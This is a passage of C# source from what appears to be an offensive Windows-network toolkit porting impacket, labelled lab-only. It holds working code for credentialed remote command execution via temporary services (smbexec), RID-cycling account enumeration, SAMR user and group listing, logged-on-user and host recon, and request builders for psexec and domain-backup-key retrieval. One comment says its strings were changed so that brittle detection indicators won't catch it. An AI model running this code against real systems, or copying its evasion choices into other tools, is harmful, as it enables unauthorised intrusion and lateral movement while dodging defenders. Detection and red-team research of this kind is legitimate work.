        const string qUsage = "usage: mssql-query <[domain/]user[:password]@host> <sql> [database=master] [port=1433]";
        Creds _c = Creds.ResolveOrExit(args, 1, qUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(qUsage); return 2; }
        string sql = args[ci++];
        string database = args.Length > ci ? args[ci++] : "master";
        int port = args.Length > ci ? int.Parse(args[ci]) : 1433;

        TdsLogin7 qlogin = TdsLogin7.ForClient(Environment.MachineName, ".Net SqlClient Data Provider", host, database);
        qlogin.ClientPid = (uint)Environment.ProcessId;
        qlogin.UserName = user;
        qlogin.Password = password;

        try
        {
            using TdsClient tds = TdsClient.Connect(host, port);
            Console.WriteLine($"Connected to {host}:{port} (TDS).");
            tds.PreLogin((uint)Environment.ProcessId);
            TdsReply loginReply = tds.Login(qlogin);
            if (!loginReply.Success)
            {
                Console.Error.WriteLine($"Login failed: {loginReply.FirstError ?? "no LOGINACK"}");
                return 1;
            }

            Console.WriteLine($"Running SQL_BATCH: {sql}");
            TdsReply reply = tds.Query(sql);
            foreach (TdsMessageToken m in reply.Messages)
            {
                Console.WriteLine($"  [{(m.IsError ? "ERROR" : "INFO")}] {m.Number} (class {m.Class}): {m.Message}");
            }

            Console.WriteLine("  (row/column decode is SQL-target-pending; the batch was emitted on the wire.)");
            return 0;
        }
        catch (Exception ex) when (ex is System.Net.Sockets.SocketException or TimeoutException or EndOfStreamException or IOException or AggregateException)
        {
            string msg = ex is AggregateException agg ? agg.InnerException?.Message ?? ex.Message : ex.Message;
            Console.Error.WriteLine($"Could not run the query on {host}:{port} ({msg}).");
            return 1;
        }
    }

    case "rpc-services":
    {
        // List the installed services via svcctl REnumServicesStatusW (the impacket
        // services.py "list" recon). Read-only: opens the SCM with ENUMERATE access,
        // enumerates, and prints each service's name, state, and display name.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Svcctl.Pipe);
        pipe.Bind(DcerpcInterface.Svcctl);

        ScHandleResult scm = Svcctl.OpenScManager(pipe, null, ScManagerAccess.Connect | ScManagerAccess.EnumerateService);
        if (!scm.Success)
        {
            Console.Error.WriteLine($"OpenSCManager failed: {Svcctl.DescribeWin32(scm.ReturnCode)}");
            return 1;
        }

        IReadOnlyList<ServiceStatusEntry> services = Svcctl.EnumerateServices(pipe, scm.Handle);
        Svcctl.CloseServiceHandle(pipe, scm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Services on {host} (via svcctl REnumServicesStatusW, {services.Count}):");
        Console.WriteLine($"  {"STATE",-14} {"NAME",-24} DISPLAY");
        foreach (ServiceStatusEntry svc in services)
        {
            Console.WriteLine($"  {svc.State,-14} {svc.Name,-24} {svc.DisplayName}");
        }

        return 0;
    }

    case "rpc-svcconfig":
    {
        // Read one service's configuration via svcctl RQueryServiceConfigW
        // (services.py per-service detail): binary path, start type, logon account.
        const string scUsage = "usage: rpc-svcconfig <[domain/]user[:password]@host> <service> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, scUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(scUsage); return 2; }
        string serviceName = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Svcctl.Pipe);
        pipe.Bind(DcerpcInterface.Svcctl);

        ScHandleResult scm = Svcctl.OpenScManager(pipe, null, ScManagerAccess.Connect);
        if (!scm.Success)
        {
            Console.Error.WriteLine($"OpenSCManager failed: {Svcctl.DescribeWin32(scm.ReturnCode)}");
            return 1;
        }

        ScHandleResult svc = Svcctl.OpenService(pipe, scm.Handle, serviceName, ServiceAccess.QueryConfig);
        if (!svc.Success)
        {
            Console.Error.WriteLine($"OpenService({serviceName}) failed: {Svcctl.DescribeWin32(svc.ReturnCode)}");
            return 1;
        }

        ServiceConfig cfg = Svcctl.QueryServiceConfig(pipe, svc.Handle);
        string description = Svcctl.QueryServiceDescription(pipe, svc.Handle);
        Svcctl.CloseServiceHandle(pipe, svc.Handle);
        Svcctl.CloseServiceHandle(pipe, scm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Service config for {serviceName} on {host}:");
        Console.WriteLine($"  Display name:  {cfg.DisplayName}");
        if (!string.IsNullOrEmpty(description))
        {
            Console.WriteLine($"  Description:   {description}");
        }
        Console.WriteLine($"  Binary path:   {cfg.BinaryPath}");
        Console.WriteLine($"  Start type:    {cfg.StartTypeName}");
        Console.WriteLine($"  Service type:  0x{cfg.ServiceType:x}");
        Console.WriteLine($"  Logon account: {cfg.StartName}");
        if (!string.IsNullOrEmpty(cfg.Dependencies))
        {
            Console.WriteLine($"  Dependencies:  {cfg.Dependencies}");
        }

        return 0;
    }

    case "rpc-svcstatus":
    {
        // Query one service's live SERVICE_STATUS via svcctl RQueryServiceStatus (opnum 6):
        // run state, accepted control codes, last exit codes.
        const string ssUsage = "usage: rpc-svcstatus <[domain/]user[:password]@host> <service> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, ssUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(ssUsage); return 2; }
        string serviceName = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Svcctl.Pipe);
        pipe.Bind(DcerpcInterface.Svcctl);

        ScHandleResult scm = Svcctl.OpenScManager(pipe, null, ScManagerAccess.Connect);
        if (!scm.Success)
        {
            Console.Error.WriteLine($"OpenSCManager failed: {Svcctl.DescribeWin32(scm.ReturnCode)}");
            return 1;
        }

        ScHandleResult svc = Svcctl.OpenService(pipe, scm.Handle, serviceName, ServiceAccess.QueryStatus);
        if (!svc.Success)
        {
            Console.Error.WriteLine($"OpenService({serviceName}) failed: {Svcctl.DescribeWin32(svc.ReturnCode)}");
            return 1;
        }

        ServiceStatus status = Svcctl.QueryServiceStatus(pipe, svc.Handle);
        Svcctl.CloseServiceHandle(pipe, svc.Handle);
        Svcctl.CloseServiceHandle(pipe, scm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Service status for {serviceName} on {host}:");
        Console.WriteLine($"  Current state:      {status.State}");
        Console.WriteLine($"  Service type:       0x{status.ServiceType:x}");
        Console.WriteLine($"  Controls accepted:  {status.ControlsAcceptedText}");
        Console.WriteLine($"  Win32 exit code:    {status.Win32ExitCode}");
        if (status.ServiceSpecificExitCode != 0)
        {
            Console.WriteLine($"  Specific exit code: {status.ServiceSpecificExitCode}");
        }
        if (status.CheckPoint != 0 || status.WaitHint != 0)
        {
            Console.WriteLine($"  Checkpoint/wait:    {status.CheckPoint} / {status.WaitHint} ms");
        }

        return 0;
    }

    case "svccreate-demo":
    {
        // Offline lab demo: print the NDR request bodies the MS-SCMR service-write path
        // (services.py / psexec) puts on the wire. Builders only — no network, no target.
        // impacket origin: dcerpc/v5/scmr.py hRCreateServiceW/hRStartServiceW/hRDeleteService.
        byte[] demoHandle = Convert.FromHexString("000000000102030405060708090a0b0c0d0e0f10");
        const string svc = "DotNetPacketSvc";
        const string bin = "%COMSPEC% /c echo lab";

        Console.WriteLine("MS-SCMR service-write request bodies (lab demo, sample values):");
        Console.WriteLine($"  sample SC_RPC_HANDLE = {Convert.ToHexString(demoHandle)}");
        Console.WriteLine();
        Console.WriteLine("RCreateServiceW (opnum 12):");
        Console.WriteLine(Hex.Dump(SvcctlWrite.BuildCreateServiceW(demoHandle, svc, svc, bin)));
        Console.WriteLine("RStartServiceW (opnum 19, no args):");
        Console.WriteLine(Hex.Dump(SvcctlWrite.BuildStartServiceW(demoHandle)));
        Console.WriteLine("RDeleteService (opnum 2):");
        Console.WriteLine(Hex.Dump(SvcctlWrite.BuildDeleteService(demoHandle)));
        return 0;
    }

    case "bkrp-retrieve-demo":
    {
        // Offline lab demo: print the MS-BKRP BackuprKey (opnum 0) request body that
        // dpapi.py `backupkeys` sends to a DC to RETRIEVE the domain backup key.
        // Builder only — no network, no target. The returned blob (not built here) feeds
        // the offline `dpapi-backupkey` parser/decrypt.
        // impacket origin: dcerpc/v5/bkrp.py BackuprKey / hBackuprKey.
        Console.WriteLine("MS-BKRP BackuprKey request (lab demo):");
        Console.WriteLine($"  interface  MSRPC_UUID_BKRP = {Bkrp.Uuid} v{Bkrp.VersionMajor}.{Bkrp.VersionMinor}");
        Console.WriteLine($"  pipe       {Bkrp.Pipe}   (ncacn_np; or ept_map over ncacn_ip_tcp:135)");
        Console.WriteLine($"  opnum      {Bkrp.OpnumBackuprKey}  (BackuprKey)");
        Console.WriteLine($"  action     BACKUPKEY_RETRIEVE_BACKUP_KEY_GUID = {Bkrp.RetrieveBackupKeyGuid}");
        Console.WriteLine();
        Console.WriteLine("BackuprKey RETRIEVE request body (empty pDataIn, dwParam=0):");
        Console.WriteLine(Hex.Dump(Bkrp.BuildRetrieveBackupKeyRequest()));
        return 0;
    }

    case "rpc-svcctl":
    {
        // Lab-only: generate the remote service-creation ("psexec") wire signature
        // via svcctl. Opens the SCM, attempts to create a BENIGN marker service,
        // and reports exactly what the server returns. Nothing destructive.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Svcctl.Pipe);
        pipe.Bind(DcerpcInterface.Svcctl);

        Console.WriteLine($"svcctl on {host} (lab service-control demo):");

        // Try the access psexec requests; fall back to a modest access to still get a handle.
        ScHandleResult scm = Svcctl.OpenScManager(pipe, null, ScManagerAccess.AllAccess);
        Console.WriteLine($"  OpenSCManager(ALL_ACCESS):  {Svcctl.DescribeWin32(scm.ReturnCode)}");
        if (!scm.Success)
        {
            scm = Svcctl.OpenScManager(pipe, null, ScManagerAccess.Connect | ScManagerAccess.EnumerateService);
            Console.WriteLine($"  OpenSCManager(CONNECT):     {Svcctl.DescribeWin32(scm.ReturnCode)}");
        }

        if (scm.Success)
        {
            const string serviceName = "DotNetPacketLab";
            const string binaryPath = @"%SystemRoot%\System32\cmd.exe /c echo netpacket-lab-marker";
            try
            {
                ScHandleResult created = Svcctl.CreateService(
                    pipe, scm.Handle, serviceName, "DotNetPacket Lab Marker", binaryPath);
                Console.WriteLine($"  CreateService(\"{serviceName}\"): {Svcctl.DescribeWin32(created.ReturnCode)}");

                if (created.Success)
                {
                    // Clean up immediately — do not leave a service behind.
                    uint del = Svcctl.DeleteService(pipe, created.Handle);
                    Console.WriteLine($"  DeleteService (cleanup):    {Svcctl.DescribeWin32(del)}");
                    Svcctl.CloseServiceHandle(pipe, created.Handle);
                }
            }
            catch (DcerpcFaultException fault)
            {
                // e.g. Samba answers CreateServiceW with nca_op_rng_error (unimplemented) —
                // the request still went on the wire; that is the signature of interest.
                Console.WriteLine($"  CreateService(\"{serviceName}\"): DCERPC fault 0x{fault.Status:X8} (rejected/unsupported by server)");
            }

            uint closed = Svcctl.CloseServiceHandle(pipe, scm.Handle);
            Console.WriteLine($"  CloseServiceHandle:         {Svcctl.DescribeWin32(closed)}");
        }

        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "smbexec":
    {
        // smbexec.py (SHARE mode, cmd shell): run a command on the target by creating a
        // one-shot svcctl service whose binary path is a %COMSPEC% line that redirects its
        // output to a file on a readable share, then grab that file back. Lab-only exec
        // primitive — observable by design (prints the crafted service binary path, the
        // random service/batch/output names, and every SCM return code). Self-cleaning:
        // the service is deleted immediately and the output file removed after reading.
        const string seUsage = "usage: smbexec <[domain/]user[:password]@host> <command> [share=C$] [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, seUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(seUsage); return 2; }
        string command = args[ci++];
        string share = args.Length > ci ? args[ci++] : "C$";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        var rng = new Random();
        string serviceName = SmbExecCommand.ServiceName(rng);
        string outputFilename = SmbExecCommand.OutputFilename(rng);
        string scriptFile = SmbExecCommand.ScriptFile(rng);
        string binaryPath = SmbExecCommand.BuildCmd(command, share, outputFilename, scriptFile);

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Svcctl.Pipe);
        pipe.Bind(DcerpcInterface.Svcctl);

        Console.WriteLine($"smbexec on {host} (SHARE mode, share={share}):");
        Console.WriteLine($"  service name:   {serviceName}");
        Console.WriteLine($"  output file:    {share}\\{outputFilename}");
        // Behaviour matches smbexec; the string tokens deliberately differ from impacket's
        // (cmd.exe vs %COMSPEC% /Q /c, %TEMP%\...cmd vs %SYSTEMROOT%\...bat, no __output_ prefix)
        // so a brittle string IOC won't catch this port — see docs/WIRE_DIFF.md.
        Console.WriteLine($"  service binPath (behaviour of smbexec, DotNetPacket fingerprint):");
        Console.WriteLine($"    {binaryPath}");

        ScHandleResult scm = Svcctl.OpenScManager(pipe, null, ScManagerAccess.AllAccess);
        Console.WriteLine($"  OpenSCManager:  {Svcctl.DescribeWin32(scm.ReturnCode)}");
        if (!scm.Success)
        {
            Console.Error.WriteLine("  Could not open the SCM; aborting.");
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        bool serviceCreated = false;
        try
        {
            // smbexec leaves dwErrorControl at SERVICE_ERROR_NORMAL and sets SERVICE_DEMAND_START.
            ScHandleResult created = Svcctl.CreateService(
                pipe, scm.Handle, serviceName, serviceName, binaryPath,
                startType: ServiceConstants.StartDemand,
                errorControl: ServiceConstants.ErrorNormal);
            Console.WriteLine($"  CreateService:  {Svcctl.DescribeWin32(created.ReturnCode)}");

            if (created.Success)
            {
                serviceCreated = true;

                // The service is bogus (a cmd line, not a real service), so StartServiceW is
                // expected to fail/time out — smbexec ignores that; the command still runs.
                try
                {
                    uint start = Svcctl.StartService(pipe, created.Handle);
                    Console.WriteLine($"  StartService:   {Svcctl.DescribeWin32(start)} (a cmd line is not a real service; failure is expected)");
                }
                catch (DcerpcFaultException fault)
                {
                    Console.WriteLine($"  StartService:   DCERPC fault 0x{fault.Status:X8} (expected — not a real service)");
                }

                uint del = Svcctl.DeleteService(pipe, created.Handle);
                Console.WriteLine($"  DeleteService:  {Svcctl.DescribeWin32(del)}");
                Svcctl.CloseServiceHandle(pipe, created.Handle);
            }
        }
        catch (DcerpcFaultException fault)
        {
            // Samba does not implement RCreateServiceW for arbitrary binaries; the request still
            // went on the wire (the signature of interest). Reported, not fatal.
            Console.WriteLine($"  CreateService:  DCERPC fault 0x{fault.Status:X8} (rejected/unsupported by server)");
        }

        Svcctl.CloseServiceHandle(pipe, scm.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        // Grab the command output off the share, then delete it.
        if (serviceCreated)
        {
            try
            {
                Smb2TreeConnectResult outTree = client.TreeConnect($@"\\{host}\{share}");
                try
                {
                    byte[] output = client.ReadFile(outTree.TreeId, outputFilename);
                    Console.WriteLine("  --- command output ---");
                    Console.WriteLine(System.Text.Encoding.UTF8.GetString(output).TrimEnd());
                    Console.WriteLine("  ----------------------");
                    client.DeleteFile(outTree.TreeId, outputFilename);
                }
                finally
                {
                    client.TreeDisconnect(outTree.TreeId);
                }
            }
            catch (IOException)
            {
                // No output file: the target never executed the cmd line (e.g. Samba — no
                // Windows SCM/cmd.exe behind svcctl). The service-creation signature is still
                // what a SOC would detect; the execution leg needs a Windows target.
                Console.WriteLine($"  (no output file on {share} — the target did not execute the command; see notes)");
            }
        }

        return 0;
    }

    case "lookupsid":
    {
        // lookupsid.py: RID cycling. Get the domain SID from lsarpc, then call LsarLookupSids over
        // a run of consecutive SIDs (domainSid-<RID>) to enumerate accounts without any directory
        // read. The RID-cycling behaviour (many LsarLookupSids over sequential SIDs) is the
        // detectable signature and is faithful to impacket; the RID window and batch size are impl
        // details (we sweep 0..maxRid in batches of 50; impacket sweeps 0..4000 in batches of
        // 1000 — a benign fingerprint divergence, not a payload).
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: lookupsid <[domain/]user[:password]@host> [maxRid=1100] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        // Positional after the target: [maxRid] [port] (both ints).
        int li = _c.NextIndex;
        int maxRid = args.Length > li && int.TryParse(args[li], out int mr) ? mr : 1100;
        if (args.Length > li) li++;
        int port = args.Length > li && int.TryParse(args[li], out int pp) ? pp : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        LsaAccountDomain account = Lsarpc.QueryAccountDomain(pipe, policy.Handle);
        string domainSid = account.Sid;
        Console.WriteLine($"Domain SID is: {domainSid}  ({account.Name})");
        Console.WriteLine();

        const int batch = 50;
        int found = 0;
        for (int start = 0; start <= maxRid; start += batch)
        {
            int end = Math.Min(start + batch - 1, maxRid);
            var sids = new List<string>();
            for (int rid = start; rid <= end; rid++)
            {
                sids.Add($"{domainSid}-{rid}");
            }

            IReadOnlyList<LsaResolvedSid> resolved;
            try
            {
                resolved = Lsat.LookupSids(pipe, policy.Handle, sids);
            }
            catch (DcerpcFaultException)
            {
                continue; // a batch the server refuses to translate — keep cycling
            }

            foreach (LsaResolvedSid r in resolved)
            {
                if (r.Use is SidNameUse.Unknown or SidNameUse.Invalid || string.IsNullOrEmpty(r.Name))
                {
                    continue;
                }

                found++;
                Console.WriteLine($"{r.InputSid,-28} {r.Display,-32} ({r.Use})");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{found} account(s) resolved (RID 0..{maxRid}).");
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-hostinfo":
    {
        // Host/OS recon via wkssvc NetrWkstaGetInfo + srvsvc NetrServerGetInfo.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");

        DcerpcPipe wkssvc = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Wkssvc.Pipe);
        wkssvc.Bind(DcerpcInterface.Wkssvc);
        WkstaInfo100 wksta = Wkssvc.NetrWkstaGetInfo(wkssvc);
        wkssvc.Close();

        DcerpcPipe srvsvc = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Srvsvc.Pipe);
        srvsvc.Bind(DcerpcInterface.Srvsvc);
        ServerInfo101 server = Srvsvc.NetrServerGetInfo(srvsvc);
        srvsvc.Close();

        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Host info for {host}:");
        Console.WriteLine("  wkssvc NetrWkstaGetInfo(100):");
        Console.WriteLine($"    ComputerName: {wksta.ComputerName}");
        Console.WriteLine($"    Domain/Group: {wksta.LanGroup}");
        Console.WriteLine($"    OS version:   {wksta.VersionMajor}.{wksta.VersionMinor} (platform {wksta.PlatformId})");
        Console.WriteLine("  srvsvc NetrServerGetInfo(101):");
        Console.WriteLine($"    Name:         {server.Name}");
        Console.WriteLine($"    OS version:   {server.VersionMajor}.{server.VersionMinor}");
        Console.WriteLine($"    Server type:  0x{server.Type:x8}");
        Console.WriteLine($"    Comment:      {server.Comment}");
        return 0;
    }

    case "rpc-loggedon":
    {
        // netview/enum4linux "who is logged on": wkssvc NetrWkstaUserEnum level 1 — the interactively
        // logged-on users (username, logon domain, logon server) over \pipe\wkssvc. Read-only recon.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe wkssvc = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Wkssvc.Pipe);
        wkssvc.Bind(DcerpcInterface.Wkssvc);
        try
        {
            IReadOnlyList<WkstaUserInfo1> loggedOn = Wkssvc.NetrWkstaUserEnum(wkssvc);
            Console.WriteLine($"Logged-on users on {host} (wkssvc NetrWkstaUserEnum level 1, {loggedOn.Count}):");
            foreach (WkstaUserInfo1 u in loggedOn)
            {
                string acct = u.LogonDomain.Length > 0 ? $@"{u.LogonDomain}\{u.UserName}" : u.UserName;
                string server = u.LogonServer.Length > 0 ? $"  (logon server {u.LogonServer})" : string.Empty;
                Console.WriteLine($"  {acct}{server}");
            }
        }
        catch (DcerpcFaultException fault)
        {
            // Samba's wkssvc does not implement NetrWkstaUserEnum (opnum 2) — it returns
            // nca_s_op_rng_error (0x1C010002), identically to stock impacket. The call still went
            // on the wire; a real Windows target answers it. See docs/WIRE_DIFF.md.
            Console.WriteLine($"Server did not answer NetrWkstaUserEnum: {fault.Message}");
            Console.WriteLine("  (Samba does not implement wkssvc opnum 2; stock impacket gets the same fault.)");
        }
        finally
        {
            wkssvc.Close();
            client.TreeDisconnect(ipc.TreeId);
        }

        return 0;
    }

    case "machine-role":
    {
        // machine_role.py (MS-DSSP): retrieve the host's machine role and primary-domain details
        // (DsRolerGetPrimaryDomainInformation over \pipe\lsarpc). Useful for "is this a DC?" gating.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(_c.DomainOrEmpty, _c.User, _c.PasswordOrEmpty);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, Dssp.Interface.Pipe);
        pipe.Bind(Dssp.Interface);
        MachineRoleInfo role = Dssp.GetPrimaryDomainInformation(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Machine Role: {role.MachineRoleName}");
        Console.WriteLine($"NetBIOS Domain Name: {role.DomainNameFlat}");
        Console.WriteLine($"Domain Name: {role.DomainNameDns}");
        Console.WriteLine($"Forest Name: {role.DomainForestName}");
        Console.WriteLine($"Domain GUID: {role.DomainGuid.ToString().ToUpperInvariant()}");
        return 0;
    }

    case "net":
    {
        // net.py: SAMR account enumeration with subcommands user|computer|group|localgroup.
        // Lists the domain's users / computers (machine accounts) / groups / local groups (aliases);
        // with a name, shows that entry's detail (a user's attributes + group memberships, or a
        // group / local group's members). Built on the same SAMR calls as rpc-enumusers/samrdump.
        const string netUsage =
            "usage: net <[domain/]user[:password]@host> <user|computer|group|localgroup> [name] [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, netUsage);
        string host = _c.Host;
        int ai = _c.NextIndex;
        string entry = ai < args.Length ? args[ai].ToLowerInvariant() : string.Empty;
        // Optional [name] then optional [port]; a bare trailing number is the port, not a name.
        string? entryName = null;
        int port = 445;
        var rest = args.Skip(ai + 1).ToList();
        if (rest.Count > 0 && int.TryParse(rest[^1], out int p)) { port = p; rest.RemoveAt(rest.Count - 1); }
        if (rest.Count > 0) { entryName = rest[0]; }

        if (entry is not ("user" or "computer" or "group" or "localgroup"))
        {
            Console.Error.WriteLine(netUsage);
            return 2;
        }

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(_c.DomainOrEmpty, _c.User, _c.PasswordOrEmpty);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.Error.WriteLine($"LookupDomain({accountDomain}) failed: 0x{lookupRc:X8}");
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);

        switch (entry)
        {
            case "user" when entryName is not null:
            {
                IReadOnlyList<SamrNameMapping> m = Samr.LookupNames(pipe, dom.Handle, new[] { entryName });
                if (m.Count == 0 || m[0].Rid == 0)
                {
                    Console.Error.WriteLine($"user '{entryName}' not found in {accountDomain}.");
                    break;
                }

                SamrHandleResult uh = Samr.OpenUser(pipe, dom.Handle, m[0].Rid);
                SamrUserAll info = Samr.QueryUserAllInfo(pipe, uh.Handle);
                Console.WriteLine($"User {info.UserName} (RID {m[0].Rid})");
                Console.WriteLine($"  Full name   : {info.FullName}");
                Console.WriteLine($"  Description : {info.AdminComment}");
                Console.WriteLine($"  Account UAC : 0x{info.UserAccountControl:x} [{Samr.AccountFlagsText(info.UserAccountControl)}]");
                Console.WriteLine($"  Last logon  : {Samr.FileTimeToUtc(info.LastLogon)?.ToString("u") ?? "(never)"}");
                IReadOnlyList<SamrGroupMembership> groups = Samr.GetGroupsForUser(pipe, uh.Handle);
                Console.WriteLine($"  Member of   : {groups.Count} group(s): {string.Join(", ", groups.Select(g => "RID " + g.Rid))}");
                Samr.CloseHandle(pipe, uh.Handle);
                break;
            }

            case "user":
            {
                SamrEnumResult users = Samr.EnumerateUsers(pipe, dom.Handle);
                Console.WriteLine($"Users in {accountDomain} ({users.Entries.Count}):");
                foreach (SamrRidEntry u in users.Entries)
                {
